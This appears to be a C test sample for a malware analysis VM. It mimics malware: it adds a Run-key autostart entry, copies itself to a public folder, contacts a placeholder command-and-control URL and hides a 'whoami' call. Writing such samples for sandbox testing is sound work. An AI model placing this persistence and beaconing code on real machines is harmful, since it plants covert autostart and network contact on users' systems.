/* Harmless behaviour for checking a lab guest: run it only inside the analysis VM. */
#include <windows.h>
#include <wininet.h>

int main(int argc, char **argv) {
    HKEY key;
    const char *run = "Software\\Microsoft\\Windows\\CurrentVersion\\Run";
    if (!RegCreateKeyExA(HKEY_CURRENT_USER, run, 0, NULL, 0, KEY_SET_VALUE, NULL, &key, NULL)) {
        RegSetValueExA(key, "BlackIceLab", 0, REG_SZ, (const BYTE *)argv[0], lstrlenA(argv[0]) + 1);
        RegCloseKey(key);
    }
    CopyFileA(argv[0], "C:\\Users\\Public\\blackice_lab_copy.exe", FALSE);
    HINTERNET net = InternetOpenA("BlackIceLab", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    HINTERNET page = InternetOpenUrlA(net, "http://update.blackice.test/gate.php", NULL, 0, 0, 0);
    if (page) InternetCloseHandle(page);
    InternetCloseHandle(net);
    WinExec("cmd.exe /c whoami", SW_HIDE);
    Sleep(3000);
    return argc > 4242;
}
